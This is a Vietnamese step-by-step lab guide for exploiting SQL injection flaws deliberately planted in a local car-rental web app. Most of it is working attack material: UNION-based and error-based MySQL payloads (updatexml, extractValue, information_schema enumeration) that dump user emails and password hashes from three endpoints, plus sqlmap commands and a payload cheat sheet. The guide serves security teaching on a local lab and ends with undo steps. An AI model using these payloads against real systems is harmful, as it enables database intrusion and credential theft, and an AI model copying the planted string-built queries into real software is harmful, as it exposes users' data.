# 📘 Hướng dẫn thực nghiệm SQLi — CHI TIẾT TỪNG BƯỚC

Tài liệu này hướng dẫn **từng bước, cho người mới**, cách tự tay khai thác 2 lỗ
hổng **UNION-based** và **Error-based** đã được cài trong code thật (xem danh
sách chỗ sửa ở [SQLI-REALAPP.md](SQLI-REALAPP.md)).

Khác với 2 file kia (liệt kê payload), file này đi theo **tư duy của người tấn
công**: dò tìm → xác nhận → khai thác dần, giải thích vì sao mỗi bước.

> ⚠️ Chỉ chạy trên local. Khi xong, hoàn tác theo mục cuối.

---

## Phần 0 — Chuẩn bị (làm 1 lần)

### 0.1. Bật server
```bash
git checkout lab/sqli
npm run dev
```
Chờ tới khi log in ra `My app is running on port ... 8080`.

### 0.2. Mở 2 cửa sổ để vừa tấn công vừa quan sát
- **Cửa sổ A — trình duyệt**: nơi bạn gõ URL tấn công. Trình duyệt tự mã hóa dấu
  cách, nên bạn gõ payload gần như nguyên văn.
- **Cửa sổ B — terminal đang chạy `npm run dev`**: mỗi request dính lỗ hổng sẽ in
  câu SQL thật ra đây, dạng:
  ```
  [VULN /cars] SQL => SELECT * FROM cars WHERE 1=1 AND brand = '<payload của bạn>' ORDER BY id DESC LIMIT 9 OFFSET 0
  ```
  **Luôn nhìn dòng này** để hiểu payload của bạn đã biến câu lệnh thành gì. Đây là
  thứ quan trọng nhất khi học.

### 0.3. Vài quy ước về mã hóa URL (quan trọng)
Khi gõ trên **thanh địa chỉ trình duyệt**:
- Dấu cách: gõ bình thường, trình duyệt tự đổi thành `%20`.
- `--` (comment MySQL) **bắt buộc có 1 dấu cách phía sau**: viết `-- ` rồi thêm
  một ký tự bất kỳ như `-` cho chắc → `-- -`.
- Nếu payload lỗi khó hiểu, thử thay chuỗi trong dấu nháy bằng **hex**
  (`'admin'` → `0x61646d696e`) để khỏi vướng dấu nháy.

Khi dùng **curl**, luôn dùng `--data-urlencode` (cho GET query) để curl tự mã hóa.

---

# PHẦN 1 — UNION-based trên trang `/cars`

Mục tiêu cuối: đọc trộm email + mật khẩu (hash) của mọi người dùng, hiển thị ngay
trên lưới xe. Nhưng ta đi **từ con số 0**, giả vờ không biết gì về code.

## Bước 1.1 — Phát hiện có lỗ hổng không

Ý tưởng: nếu input được ghép thẳng vào SQL, thêm **một dấu nháy đơn** sẽ làm vỡ
cú pháp ⇒ lỗi.

| Gõ vào trình duyệt | Kỳ vọng | Ý nghĩa |
|---|---|---|
| `http://localhost:8080/cars?brand=Toyota` | Trang bình thường (200) | input hợp lệ |
| `http://localhost:8080/cars?brand='` | **Lỗi 500** | dấu nháy làm vỡ SQL ⇒ **có lỗ hổng** |

Nhìn cửa sổ B, bạn thấy SQL thành `... brand = ''' ...` (3 dấu nháy) ⇒ sai cú pháp.

✅ **Kết luận:** tham số `brand` dính SQL injection.

## Bước 1.2 — Đếm số cột của câu SELECT gốc

UNION yêu cầu câu SELECT chèn vào phải có **đúng số cột** bằng câu gốc. Dò bằng
`ORDER BY <n>`: tăng `n` tới khi lỗi.

```
http://localhost:8080/cars?brand=' ORDER BY 1 -- -      → OK (200)
http://localhost:8080/cars?brand=' ORDER BY 10 -- -     → OK (200)
http://localhost:8080/cars?brand=' ORDER BY 11 -- -     → LỖI (500)
```
Lỗi ở 11, OK ở 10 ⇒ **câu gốc có 10 cột**.

> Vì sao dùng `ORDER BY` để đếm? Vì nó không cần biết kiểu dữ liệu từng cột,
> chỉ cần số thứ tự cột tồn tại hay không.

## Bước 1.3 — Tìm cột nào được in ra màn hình

Không phải cột nào cũng hiển thị. Chèn UNION với các **chuỗi đánh dấu** để xem
cái nào xuất hiện:

```
http://localhost:8080/cars?brand=' UNION SELECT 1,'AAAA',3,'x','x',6,'BBBB',8,'x','x' -- -
```
(Đủ 10 giá trị. Đặt chuỗi dễ nhận ở vài vị trí.)

Trên trang sẽ xuất hiện một "chiếc xe" có **tên = AAAA** và **hãng = BBBB**.
⇒ **Cột 2 (hiển thị làm tên) và cột 7 (hiển thị làm hãng) là nơi ta đổ dữ liệu
trộm vào.** (Đã kiểm chứng.)

## Bước 1.4 — Lấy thông tin hệ thống (khởi động)

Thay chuỗi đánh dấu bằng hàm dựng sẵn của MySQL:

```
http://localhost:8080/cars?brand=' UNION SELECT 1,version(),3,'x','x',6,database(),8,'x','x' -- -
```
→ "tên xe" = phiên bản MySQL (vd `8.0.43`), "hãng" = tên DB (`rentacar`).

## Bước 1.5 — Liệt kê các bảng trong database

```
http://localhost:8080/cars?brand=' UNION SELECT 1,table_name,3,'x','x',6,table_schema,8,'x','x' FROM information_schema.tables WHERE table_schema=database() -- -
```
→ Mỗi "chiếc xe" là một bảng: `users`, `cars`, `rentals`, `session`, …

## Bước 1.6 — Liệt kê các cột của bảng `users`

```
http://localhost:8080/cars?brand=' UNION SELECT 1,column_name,3,'x','x',6,'users',8,'x','x' FROM information_schema.columns WHERE table_name='users' -- -
```
→ Thấy: `id, username, password, fullname, address, phone, accountType, avatar, roleId`.
Giờ ta biết cột cần trộm là `username` và `password`.

## Bước 1.7 — Trích toàn bộ email + mật khẩu (mục tiêu cuối)

```
http://localhost:8080/cars?brand=' UNION SELECT 1,username,3,'x','x',6,password,8,'x','x' FROM users -- -
```
→ Mỗi user hiện thành một "chiếc xe": **tên = email**, **hãng = chuỗi hash
`$2b$10$...`**. (Đã kiểm chứng: 5 email + hash.)

**curl tương đương (bước cuối):**
```bash
curl -s -G "http://localhost:8080/cars" \
  --data-urlencode "brand=' UNION SELECT 1,username,3,'x','x',6,password,8,'x','x' FROM users -- -"
```

### Tóm tắt luồng UNION
phát hiện (`'`) → đếm cột (`ORDER BY`) → tìm cột hiển thị (marker) → thử hàm hệ
thống → liệt kê bảng → liệt kê cột → dump dữ liệu.

---

# PHẦN 2 — Error-based trên trang `/car/:id`

Dùng khi dữ liệu **không hiện ra trang**, nhưng **thông báo lỗi DB bị lộ**. Ta ép
MySQL báo lỗi mà trong lời báo lỗi có kèm dữ liệu muốn trộm.

## Bước 2.1 — Phát hiện

```
http://localhost:8080/car/17        → trang chi tiết xe bình thường
http://localhost:8080/car/17'       → "DB error: ... You have an error in your SQL syntax ..."
```
Thấy lộ lỗi cú pháp ⇒ **có lỗ hổng, và lỗi bị trả về client** (điều kiện cần cho
error-based).

> Dùng id có thật (17, 19, 20…). Trong DB này id xe bắt đầu từ ~17.

## Bước 2.2 — Xác nhận SQL thực sự chạy biểu thức của ta

```
http://localhost:8080/car/17 AND 1=1      → trang xe hiện bình thường (200, điều kiện đúng)
http://localhost:8080/car/17 AND 1=2      → trang lỗi (500, không có xe nào khớp)
```
Phản hồi **khác nhau rõ rệt** (200 có xe ↔ 500 không xe) ⇒ phần `AND ...` của ta
được DB thực thi. Chính sự khác biệt này là nền tảng của boolean-based blind:
thay `1=1` bằng một câu hỏi đúng/sai về dữ liệu (vd `(SELECT COUNT(*) FROM
users)>3`) rồi suy ra câu trả lời từ việc trang ra 200 hay 500.

## Bước 2.3 — Lấy version + tên DB bằng `updatexml`

```
http://localhost:8080/car/17 AND updatexml(1,concat(0x7e,version(),0x3a,database()),1)
```
→ `DB error: ... XPATH syntax error: '~8.0.43:rentacar'` ✅

**Giải thích:** `updatexml`/`extractValue` cần tham số XPATH hợp lệ. Ta nhét
`~` (0x7e) + dữ liệu vào ⇒ MySQL coi là XPATH sai ⇒ **in dữ liệu đó ra trong lời
báo lỗi**. `0x3a` là dấu `:`.

## Bước 2.4 — Lấy username đầu tiên bằng `extractValue`

```
http://localhost:8080/car/17 AND extractValue(1,concat(0x7e,(SELECT username FROM users LIMIT 1)))
```
→ `XPATH syntax error: '~admin@gmail.com'` ✅

## Bước 2.5 — Lấy mật khẩu của một user cụ thể (mẹo hex)

Chuỗi `'admin@gmail.com'` nằm trong ngữ cảnh đã có nháy sẽ gây rối. Đổi sang hex:
`admin@gmail.com` = `0x61646d696e40676d61696c2e636f6d`.

```
http://localhost:8080/car/17 AND extractValue(1,concat(0x7e,(SELECT password FROM users WHERE username=0x61646d696e40676d61696c2e636f6d)))
```
→ `XPATH syntax error: '~$2b$10$efade2WOZu24ODvnioHTROai'`

> Cách tạo hex nhanh (bash):
> ```bash
> printf '%s' "admin@gmail.com" | xxd -p    # -> 61646d696e40676d61696c2e636f6d
> ```

## Bước 2.6 — Vượt giới hạn 32 ký tự

Lỗi XPATH chỉ in ~32 ký tự đầu, mà hash dài 60. Lấy phần sau bằng `SUBSTRING`:

```
http://localhost:8080/car/17 AND extractValue(1,concat(0x7e,SUBSTRING((SELECT password FROM users LIMIT 1),20,20)))
```
`SUBSTRING(chuỗi, 20, 20)` = lấy 20 ký tự kể từ vị trí 20. Ghép các mảnh lại sẽ
ra hash đầy đủ. (Đã kiểm chứng: `~ODvnioHTROaifJmC4k3/`.)

## Bước 2.7 — Duyệt qua từng user

```
.../car/17 AND extractValue(1,concat(0x7e,(SELECT username FROM users LIMIT 1 OFFSET 0)))   → user thứ 1
.../car/17 AND extractValue(1,concat(0x7e,(SELECT username FROM users LIMIT 1 OFFSET 1)))   → user thứ 2
```
Tăng `OFFSET` để lấy lần lượt. Đếm tổng trước bằng:
```
.../car/17 AND extractValue(1,concat(0x7e,(SELECT COUNT(*) FROM users)))   → '~5'
```

---

# PHẦN 3 — Cả hai kiểu trên `/handle-view-user/:id` (không cần đăng nhập)

Endpoint này mở cho mọi người và đụng thẳng bảng `users`.

### UNION (bảng users có 9 cột, trang hiển thị cột 2,4,5,6)
```
http://localhost:8080/handle-view-user/-1 UNION SELECT 1,username,password,password,password,password,1,'x',1 FROM users WHERE username='admin@gmail.com' -- -
```
→ Hash của admin hiện trong ô fullname/address/phone của form.

### Error-based
```
http://localhost:8080/handle-view-user/1 AND extractValue(1,concat(0x7e,(SELECT COUNT(*) FROM users)))     → '~5'
http://localhost:8080/handle-view-user/1 AND extractValue(1,concat(0x7e,(SELECT password FROM users WHERE username=0x61646d696e40676d61696c2e636f6d)))
```

---

# PHẦN 4 — Tự động hóa bằng sqlmap (tùy chọn)

Khi đã hiểu thủ công, dùng `sqlmap` để thấy công cụ làm thay mọi bước trên.

### 4.1. Cài (nếu chưa có)
```bash
pip install sqlmap        # hoặc: git clone https://github.com/sqlmapproject/sqlmap
```

### 4.2. Dò lỗ hổng ở tham số `brand`
```bash
sqlmap -u "http://localhost:8080/cars?brand=Toyota" -p brand --batch
```
sqlmap sẽ tự thử và báo `brand` dính injection kiểu gì (UNION, error-based…).

### 4.3. Khai thác dần
```bash
# liệt kê database
sqlmap -u "http://localhost:8080/cars?brand=Toyota" -p brand --batch --dbs
# liệt kê bảng trong rentacar
sqlmap -u "http://localhost:8080/cars?brand=Toyota" -p brand --batch -D rentacar --tables
# dump bảng users
sqlmap -u "http://localhost:8080/cars?brand=Toyota" -p brand --batch -D rentacar -T users --dump
```

### 4.4. Trên endpoint khác
```bash
sqlmap -u "http://localhost:8080/car/17" -p "#1*" --batch        # chèn vào path param
sqlmap -u "http://localhost:8080/handle-view-user/5" -p "#1*" --batch
```

---

# Bảng tra payload nhanh

| Mục đích | Endpoint | Payload (phần chèn) |
|---|---|---|
| Phát hiện | `/cars?brand=` | `'` |
| Đếm cột | `/cars?brand=` | `' ORDER BY 11 -- -` |
| Tìm cột hiện | `/cars?brand=` | `' UNION SELECT 1,'A',3,'x','x',6,'B',8,'x','x' -- -` |
| Dump user | `/cars?brand=` | `' UNION SELECT 1,username,3,'x','x',6,password,8,'x','x' FROM users -- -` |
| Phát hiện | `/car/:id` | `17'` |
| Error version | `/car/:id` | `17 AND updatexml(1,concat(0x7e,version()),1)` |
| Error username | `/car/:id` | `17 AND extractValue(1,concat(0x7e,(SELECT username FROM users LIMIT 1)))` |

---

# Checklist "mình đã hiểu gì sau bài này"

- [ ] Vì sao thêm `'` lại gây lỗi 500 (hiểu chuỗi SQL bị vỡ).
- [ ] `ORDER BY n` dùng để đếm cột như thế nào.
- [ ] Vì sao UNION cần đúng số cột.
- [ ] Tại sao chỉ vài cột hiện ra trang, số còn lại thì không.
- [ ] `information_schema` cho attacker biết mọi bảng/cột.
- [ ] Cơ chế error-based: ép lỗi XPATH để lộ dữ liệu, và giới hạn ~32 ký tự.
- [ ] Vì sao bản ORM gốc (`findMany({where})`, `findUnique`) **miễn nhiễm** —
      xem mục 6 trong [SQLI-REALAPP.md](SQLI-REALAPP.md).

---

# Hoàn tác & dọn dẹp

```bash
# tắt server: Ctrl + C ở cửa sổ npm run dev

# trả code về an toàn (5 file đã sửa)
git checkout -- src/services/car.service.ts \
                src/services/item.service.ts \
                src/controllers/client/client.controller.ts \
                src/services/user.service.ts \
                src/controllers/user.controller.ts

# chạy lại các payload trên -> tất cả phải THẤT BẠI
```
